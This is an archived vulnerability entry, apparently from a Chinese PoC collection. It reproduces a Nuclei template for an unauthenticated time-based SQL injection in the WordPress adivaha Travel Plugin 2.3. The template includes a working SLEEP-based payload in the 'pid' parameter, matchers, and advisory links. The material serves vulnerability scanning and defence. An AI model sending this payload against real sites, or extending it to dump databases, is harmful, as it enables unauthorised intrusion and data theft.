---
title: 'wp-adivaha-sqli: WordPress adivaha Travel Plugin 2.3 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress adivaha Travel Plugin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-adivaha-sqli.yaml
biupoc_url: https://poc.biu.life/ti/4Qtr5S65Ri2Q6DmiirrPTNYdSrWyHZQTHKtHk60K8HSQtbFkg92Nflzj65HEX8soKEBClMBUIOwLKX4TxRVmncOByPux7JbdaXIqbbXEgPuwmn7QTejK
references:
- https://www.vulncheck.com/advisories/wordpress-adivaha-travel-plugin-sql-injection-via-pid
- https://www.sentinelone.com/vulnerability-database/cve-2023-54359/
- https://nvd.nist.gov/vuln/detail/CVE-2023-54359
- https://github.com/advisories/GHSA-4hfq-67c2-xq9j
- https://npulse.net/en/exploits/51655
- https://www.nmmapper.com/nvd/cve/CVE-2023-54359/
- https://s4e.io/tools/wordpress-adivaha-travel-plugin-sql-injection
- https://freshysites.com/security-bulletins/adivaha-travel-plugin-vulnerability-cve-2023-54359/
- https://app.opencve.io/cve/CVE-2023-54359
- https://cve.imfht.com/product/WordPress%20adivaha%20Travel%20Plugin?lang=en
---

# wp-adivaha-sqli: WordPress adivaha Travel Plugin 2.3 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4Qtr5S65Ri2Q6DmiirrPTNYdSrWyHZQTHKtHk60K8HSQtbFkg92Nflzj65HEX8soKEBClMBUIOwLKX4TxRVmncOByPux7JbdaXIqbbXEgPuwmn7QTejK) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress adivaha Travel Plugin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

An unauthenticated Time-Based SQL injection found in adivaha Travel Plugin 2.3 allows a remote attacker to retrieve the contents of an entire database.

## PoC

```yaml
id: wp-adivaha-sqli

info:
  name: WordPress adivaha Travel Plugin 2.3 - SQL Injection
  author: theamanrawat
  severity: high
  description: |
    An unauthenticated Time-Based SQL injection found in adivaha Travel Plugin 2.3 allows a remote attacker to retrieve the contents of an entire database.
  reference:
    - https://wordpress.org/plugins/adiaha-hotel/
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    publicwww-query: "/wp-content/plugins/adiaha-hotel/"
  tags: time-based-sqli,sqli,adivaha,wordpress,wp,wp-plugin,vuln

http:
  - raw:
      - |
        @timeout: 25s
        GET /mobile-app/v3/?pid='+AND+(SELECT+6398+FROM+(SELECT(SLEEP(7)))zoQK)+AND+'Zbtn'='Zbtn&isMobile=chatbot HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - duration>=7
          - status_code == 200
          - contains(body, "adivaha")
        condition: and
# digest: 4b0a004830460221009ef5d174f1556a9b55906c86512405984ad67f35b11677f5a586789e4dae66bc0221008a9ab3eafd507022bd9bf55003410871e6693a90443e2bb93888512273d28c0e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-adivaha-sqli-wordpress-adivaha-travel-plugin-2-3-sql-injection.yaml`](../../pocs/2025/2025_wp-adivaha-sqli-wordpress-adivaha-travel-plugin-2-3-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-adivaha-sqli.yaml
- https://www.vulncheck.com/advisories/wordpress-adivaha-travel-plugin-sql-injection-via-pid
- https://www.sentinelone.com/vulnerability-database/cve-2023-54359/
- https://nvd.nist.gov/vuln/detail/CVE-2023-54359
- https://github.com/advisories/GHSA-4hfq-67c2-xq9j
- https://npulse.net/en/exploits/51655
- https://www.nmmapper.com/nvd/cve/CVE-2023-54359/
- https://s4e.io/tools/wordpress-adivaha-travel-plugin-sql-injection
- https://freshysites.com/security-bulletins/adivaha-travel-plugin-vulnerability-cve-2023-54359/
- https://app.opencve.io/cve/CVE-2023-54359
- https://cve.imfht.com/product/WordPress%20adivaha%20Travel%20Plugin?lang=en
